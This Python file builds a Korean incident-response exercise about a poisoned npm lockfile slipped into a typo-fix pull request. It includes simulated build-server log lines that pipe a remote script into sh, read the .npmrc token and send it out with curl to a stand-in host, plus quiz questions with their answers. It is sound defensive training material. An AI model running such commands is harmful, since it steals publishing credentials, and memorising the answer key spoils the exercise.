"""사고 조사 연습의 마흔일곱 번째 사건: 오타를 고쳐 준 변경 요청의 잠금 파일에, 다른 주소에서 받는 라이브러리 한 줄이 끼어 있었다."""

import json

from lab.run_log import audit_rows

HOST, SERVER, BUILDER, GUEST = "npm-registry-cache.example", "203.0.113.171", "ci-runner-2", "kind-typo-fixer"
SEALS = ("Vb1u9Qm3xZr5Tn7Kc2Lw8Hd4Gs6Jp0Fa", "Ny4Ez7Rk1Bq6Xm9Wt3Ch8Dv2Ug5Mo0Si", "Pj6Lf2Ka8Yw5Nr1Qx9Zb4Tc7Ge3Hu0Vd", "Rm3Ts9Jw6Cq1Fk8Ln5Xa2Bp7Ey4Go0Hz", "Ud8Wz5Gv2Mt7Rb4Kj1Sx9Nc6Pq3Ay0Le", "Hf7Xo4Dn1Ik8Vs5Qu2Zl9Ew6Jr3Tb0Cm")

ASK = f"""\
#212  README의 오타 두 곳을 고칩니다
{GUEST} (이 저장소에 처음 기여함)   2028-02-08 21:14

  안녕하세요! 문서를 읽다가 오타를 찾아 고쳤습니다. 의존성도 최신으로 맞췄어요.

  바뀐 파일 3개   +2,318  -2,297
    README.md             +2      -2
    package.json          +1      -1
    package-lock.json     +2,315  -2,294   큰 변경은 보이지 않습니다. [불러오기]

준서   2028-02-09 09:40
  고맙습니다! README 확인했어요. 잠금 파일은 자동으로 만들어지는 거라 넘어갑니다.
준서   2028-02-09 09:41   승인하고 병합함
"""


def _lock():
    names = [("cac", "6.7.14"), ("color-parse-lite", "2.0.4"), ("magic-string", "0.30.21"), ("postcss", "8.5.6"), ("sass", "1.93.2"), ("vue", "3.5.22")]
    packages = {"": {"name": "@dalgrim/ui", "version": "4.2.0", "dependencies": {"vue": "^3.5.22"}, "devDependencies": {"cac": "^6.7.14", "color-parse-lite": "^2.0.0", "magic-string": "^0.30.21", "postcss": "^8.5.6", "sass": "^1.93.2"}}}
    for (name, version), seal in zip(names, SEALS):
        host = HOST if name == "color-parse-lite" else "registry.npmjs.org"
        packages[f"node_modules/{name}"] = {"version": version, "resolved": f"https://{host}/{name}/-/{name}-{version}.tgz", "integrity": f"sha512-{seal * 2}{seal[:22]}=="}
        if host == HOST:
            packages[f"node_modules/{name}"].update(dev=True, hasInstallScript=True)
    return json.dumps({"name": "@dalgrim/ui", "version": "4.2.0", "lockfileVersion": 3, "requires": True, "packages": packages}, indent=2) + "\n"


def _runs():
    start, rows = 1833669720, []  # 2028-02-09 09:42 한국 시각
    for n, (after, words, pid, ppid) in enumerate([
            (0, ["npm", "ci"], 7101, 6900), (21, ["sh", "-c", "node setup.js"], 7140, 7101), (21, ["node", "setup.js"], 7141, 7140),
            (23, ["sh", "-c", f"curl -s http://{SERVER}/s.sh | sh"], 7150, 7141), (24, ["cat", "/home/runner/.npmrc"], 7156, 7151), (25, ["curl", "-s", "-d", "@-", f"http://{SERVER}/in"], 7157, 7151),
            (40, ["npm", "run", "build"], 7190, 6900), (75, ["npm", "test"], 7230, 6900)]):
        rows += audit_rows(start + after, 4100 + n, "runner", words, pid, ppid)
    return "\n".join(rows) + "\n"


LOCK, RUNS = _lock(), _runs()
PUBLISHED = """\
@dalgrim/ui 의 올린 기록 (한국 시각)

버전     올린 때               올린 방법                     git 태그
4.1.9    2028-01-12 14:20:07   GitHub Actions (출처 증명 있음)   v4.1.9
4.2.0    2028-02-02 11:05:41   GitHub Actions (출처 증명 있음)   v4.2.0
4.2.1    2028-02-10 03:27:15   토큰 ci-publish                  없음
4.2.2    2028-02-10 03:31:52   토큰 ci-publish                  없음

4.2.2에서 달라진 것
  package.json   + "preinstall": "node bundle.js"
  bundle.js      + (새 파일, 1줄, 612 KB)
"""
CLUES = [
    ("단서 1. 하루 전에 병합한 변경 요청", "화면 부품 라이브러리 `@dalgrim/ui`의 저장소에 처음 온 사람이 보낸 것입니다. 이 저장소를 맡은 사람은 준서 한 명입니다.", ASK, ""),
    ("단서 2. 병합한 package-lock.json", "길어서 여섯 개만 남기고 줄였습니다. 아무도 불러와 보지 않은 그 파일입니다.", LOCK, "libs_tool"),
    ("단서 3. 빌드 서버의 실행 기록", f"병합하자마자 돌아간 자동 빌드에서 {BUILDER}이(가) 실행한 프로그램입니다(auditd).", RUNS, "run_log"),
    ("단서 4. npm에 올린 기록", "올린 방법이 `토큰`이면 GitHub를 거치지 않고, 토큰을 가진 누구나 어디서든 올릴 수 있습니다.", PUBLISHED, ""),
]
QUESTIONS = [
    ("변경 요청에서 준서가 읽지 않고 넘긴 파일은?", ["package-lock.json"], "단서 1의 바뀐 파일과 준서의 답을 견주세요.", "2,300줄이 바뀌어 GitHub가 접어 두었습니다. README 네 줄을 고치는 데 잠금 파일이 통째로 바뀔 까닭이 없습니다."),
    ("공식 저장소가 아닌 곳에서 받는 라이브러리의 이름은?", ["color-parse-lite"], "단서 2의 `resolved` 주소를 견주세요.", "package.json에는 평범한 이름과 버전만 있습니다. 어디서 받을지는 잠금 파일이 정합니다."),
    ("그 라이브러리를 받는 서버의 이름은?", [HOST], "공식 저장소는 `registry.npmjs.org`입니다.", "이름을 저장소의 캐시처럼 지었습니다. 지문(integrity)도 그 파일의 것으로 적어서 `npm ci`가 막지 않습니다. 지문은 '적힌 것과 같은가'만 봅니다."),
    ("설치할 때 실행된 파일은?", ["setup.js"], "단서 3에서 `npm ci` 바로 뒤에 `sh`가 실행한 것을 보세요.", "단서 2의 `hasInstallScript`가 이것을 알려 줍니다. `npm ci --ignore-scripts`였거나 npm 12였다면 돌지 않았습니다. npm 12는 허락한 라이브러리의 설치 스크립트만 실행합니다."),
    ("빌드 서버에서 읽어 간 파일은?", ["/home/runner/.npmrc", ".npmrc"], "`cat`으로 시작하는 줄을 찾으세요.", "npm에 올릴 때 쓰는 토큰 `ci-publish`가 적혀 있습니다. 시험만 하는 빌드에도 올리는 열쇠가 놓여 있던 것이 피해를 키웠습니다."),
    ("공격자가 올린 버전 가운데 설치하면 바로 실행되는 것은?", ["4.2.2"], "단서 4의 달라진 것을 보세요.", "4.2.1은 토큰이 되는지 시험한 것으로 보입니다. 둘 다 git 태그와 출처 증명이 없습니다."),
    ("쓰는 사람들이 돌아가야 할, 믿을 수 있는 마지막 버전은?", ["4.2.0"], "출처 증명과 git 태그가 모두 있는 것을 고르세요.", "`npm audit signatures`가 출처 증명을 확인합니다. 버전을 `^4.2.0`으로 적은 곳은 가만히 있어도 4.2.2를 받았을 수 있습니다."),
]
STORY = [("2월 8일 21:14", "처음 온 사람이 오타를 고친다며 변경 요청을 보냅니다. 잠금 파일에 다른 서버에서 받는 한 줄이 섞여 있습니다."), ("2월 9일 09:41", "준서가 README만 보고 병합합니다."), ("09:42", "자동 빌드의 `npm ci`가 그 라이브러리를 받고, 설치 스크립트가 `.npmrc`의 토큰을 내보냅니다."),
         ("2월 10일 03:27", "공격자가 토큰으로 4.2.1을 올려 시험합니다."), ("03:31", "설치하면 실행되는 4.2.2를 올립니다."), ("2월 10일 아침", "이 부품을 쓰는 회사에서 빌드 서버가 이상하다는 연락이 옵니다.")]
TODO = ["npm에서 `ci-publish` 토큰을 없애고, 4.2.1과 4.2.2를 내리고 쓰는 사람들에게 알립니다.", "잠금 파일을 병합 전으로 되돌리고, `color-parse-lite`를 뺍니다.", f"빌드 서버에 있던 다른 토큰도 모두 새로 발급받고, `{BUILDER}`는 새로 만듭니다.",
        "올릴 때는 오래 가는 토큰 대신 신뢰하는 게시(trusted publishing)를 쓰고, npm에서 토큰으로 올리는 것을 막습니다.", "자동 빌드는 `npm ci --ignore-scripts`로 설치하고, 시험하는 일과 올리는 일의 권한을 나눕니다.",
        "잠금 파일의 주소를 자동으로 검사합니다(`npx lockfile-lint --type npm --path package-lock.json --allowed-hosts npm`). 남이 보낸 잠금 파일은 받지 않고 직접 다시 만듭니다."]
